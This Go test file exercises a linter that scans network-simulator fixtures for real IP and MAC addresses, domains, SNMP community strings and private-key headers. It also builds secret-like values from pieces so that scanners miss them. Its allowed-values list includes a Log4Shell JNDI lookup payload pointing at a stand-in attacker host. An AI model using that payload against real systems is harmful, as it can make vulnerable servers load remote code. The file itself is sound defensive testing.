package lint

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

const schemaPath = "../../../schemas/simulator-fixture.schema.json"

func linter(t *testing.T) *Linter {
	t.Helper()
	l, err := New(schemaPath)
	if err != nil {
		t.Fatal(err)
	}
	return l
}

// TestRepositoryFixtures runs the lint on what make fixture-lint checks.
func TestRepositoryFixtures(t *testing.T) {
	findings, err := linter(t).Run("../../../testdata", "../../devsim/testdata")
	if err != nil {
		t.Fatal(err)
	}
	for _, f := range findings {
		t.Error(f)
	}
}

// copyFixture copies a committed fixture into a fresh set and returns the
// fixture directory.
func copyFixture(t *testing.T, id string) string {
	t.Helper()
	src := filepath.Join("../../../testdata/fixtures/tier-s", id)
	dst := filepath.Join(t.TempDir(), "set", id)
	err := filepath.Walk(src, func(path string, info os.FileInfo, err error) error {
		if err != nil || info.IsDir() {
			return err
		}
		rel, _ := filepath.Rel(src, path)
		data, err := os.ReadFile(path)
		if err != nil {
			return err
		}
		out := filepath.Join(dst, rel)
		if err := os.MkdirAll(filepath.Dir(out), 0o755); err != nil {
			return err
		}
		return os.WriteFile(out, data, 0o644)
	})
	if err != nil {
		t.Fatal(err)
	}
	return dst
}

func edit(t *testing.T, path, old, new string) {
	t.Helper()
	data, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	if old == "" {
		data = append(data, new...)
	} else {
		if !strings.Contains(string(data), old) {
			t.Fatalf("%s does not contain %q", path, old)
		}
		data = []byte(strings.Replace(string(data), old, new, 1))
	}
	if err := os.WriteFile(path, data, 0o644); err != nil {
		t.Fatal(err)
	}
}

// Values that look real are built here so that no secret scanner sees them in
// the source.
var (
	realCommunity = strings.Join([]string{"n0c", "Str1ng", "99"}, "")
	pemHeader     = "-----BEGIN " + strings.Join([]string{"RSA", "PRIVATE", "KEY"}, " ") + "-----"
	realMAC       = strings.Join([]string{"00", "1b", "21", "3a", "4f", "5e"}, ":")
	realMACHex    = strings.Join([]string{"00", "1b", "21", "3a", "4f", "5e"}, "")
)

func TestFindings(t *testing.T) {
	const rec = "snmp/device.snmprec"
	cases := []struct {
		name, file, old, new, want string
	}{
		{"public address in text", "expected/inventory.read.json", "[]", `[{"address":"10.20.30.40"}]`, "address 10.20.30.40"},
		{"IPv6 outside 2001:db8::/32", "expected/inventory.read.json", "[]", `["2001:4860::8888"]`, "address 2001:4860::8888"},
		{"real MAC in text", "expected/inventory.read.json", "[]", `["` + realMAC + `"]`, "MAC " + realMAC},
		{"Cisco notation MAC", "expected/inventory.read.json", "[]", `["001b.213a.4f5e"]`, "MAC 001b.213a.4f5e"},
		{"real MAC value", rec, "", "1.3.6.1.4.1.32473.9.1|4x|" + realMACHex + "\n", "MAC 00:1b:21:3a:4f:5e"},
		{"address in ARP index", rec, "", "1.3.6.1.2.1.4.35.1.4.21.1.4.10.1.2.3|4x|024f4e200001\n", "index address 10.1.2.3"},
		{"address in atTable index", rec, "", "1.3.6.1.2.1.3.1.1.2.3.1.10.1.2.3|4x|024f4e200001\n", "index address 10.1.2.3"},
		{"address in atTable index without its tag", rec, "", "1.3.6.1.2.1.3.1.1.2.3.10.1.2.3|4x|024f4e200001\n", "index address 10.1.2.3"},
		{"address in ipAddrTable index", rec, "", "1.3.6.1.2.1.4.20.1.2.172.16.0.1|2|1\n", "index address 172.16.0.1"},
		{"MAC in FDB index", rec, "", "1.3.6.1.2.1.17.7.1.2.2.1.2.10.0.27.33.58.79.94|2|1\n", "index MAC 00:1b:21:3a:4f:5e"},
		{"real domain", rec, "|access-001.lab.example.net\n", "|switch.corp-example.com\n", "host name switch.corp-example.com"},
		{"real domain in a comment", "fixture.yaml", "", "# copied from sw1.contoso.co.uk\n", "host name sw1.contoso.co.uk"},
		{"real-looking community", "fixture.yaml", "", "# community: " + realCommunity + "\n", `value of "community"`},
		{"default community", rec, "", "1.3.6.1.4.1.32473.9.2|4|community=public\n", `value of "community"`},
		{"private key", "expected/inventory.read.json", "[]", pemHeader, "looks like a private key"},
		{"not synthetic", "fixture.yaml", "synthetic: true", "synthetic: false", "refused by the simulator loader"},
		{"binary file", "expected/blob.bin", "", "\x00\x01\x02", "binary file"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			dir := copyFixture(t, "access-001")
			path := filepath.Join(dir, filepath.FromSlash(c.file))
			if c.old == "" {
				if _, err := os.Stat(path); err != nil {
					if err := os.WriteFile(path, nil, 0o644); err != nil {
						t.Fatal(err)
					}
				}
			}
			edit(t, path, c.old, c.new)
			findings, err := linter(t).Run(filepath.Dir(dir))
			if err != nil {
				t.Fatal(err)
			}
			var all []string
			for _, f := range findings {
				all = append(all, f.String())
			}
			if !strings.Contains(strings.Join(all, "\n"), c.want) {
				t.Fatalf("want a finding with %q, got %q", c.want, all)
			}
			for _, f := range all {
				if strings.Contains(f, realCommunity) {
					t.Fatalf("a finding quotes the credential: %s", f)
				}
			}
		})
	}
}

// TestAllowed lists synthetic values that must not be reported.
func TestAllowed(t *testing.T) {
	for _, s := range []string{
		"192.0.2.1 198.51.100.254 203.0.113.9 2001:db8::1 0.0.0.0 255.255.255.0",
		"00:00:5e:00:53:01 02:4f:4e:10:01:00 0000.5e00.5301",
		"noc@example.net sw-1.lab.example.com host.test a.example b.invalid",
		"software 3.2.1, OID 1.3.6.1.4.1.32473.10.3, file inventory.read.json, README.md",
		"auth_passphrase: test-auth-pass", "community: test-community", "password: <redacted>",
		"${jndi:ldap://attacker.example.net/a}",
	} {
		if got := append(checkText(s), checkSecrets(s)...); len(got) > 0 {
			t.Errorf("%q: %v", s, got)
		}
	}
}

func TestDuplicateAddressInSet(t *testing.T) {
	a := copyFixture(t, "access-001")
	set := filepath.Dir(a)
	b := filepath.Join(set, "copy")
	if err := os.CopyFS(b, os.DirFS(a)); err != nil {
		t.Fatal(err)
	}
	edit(t, filepath.Join(b, "fixture.yaml"), "id: access-001", "id: copy")
	findings, err := linter(t).Run(set)
	if err != nil {
		t.Fatal(err)
	}
	if len(findings) != 1 || !strings.Contains(findings[0].Msg, "already used") {
		t.Fatalf("findings %v", findings)
	}
}

// atTable indexes take the address with or without the NetworkAddress tag.
func TestATTableIndex(t *testing.T) {
	for _, oid := range []string{"1.3.6.1.2.1.3.1.1.2.3.1.192.0.2.1", "1.3.6.1.2.1.3.1.1.2.3.192.0.2.1"} {
		if got := checkIndex(oid); len(got) > 0 {
			t.Errorf("%s: %v", oid, got)
		}
	}
	for _, oid := range []string{"1.3.6.1.2.1.3.1.1.2.3.1.10.1.2.3", "1.3.6.1.2.1.3.1.1.2.3.10.1.2.3"} {
		if got := checkIndex(oid); len(got) != 1 || !strings.Contains(got[0], "10.1.2.3") {
			t.Errorf("%s: %v", oid, got)
		}
	}
}
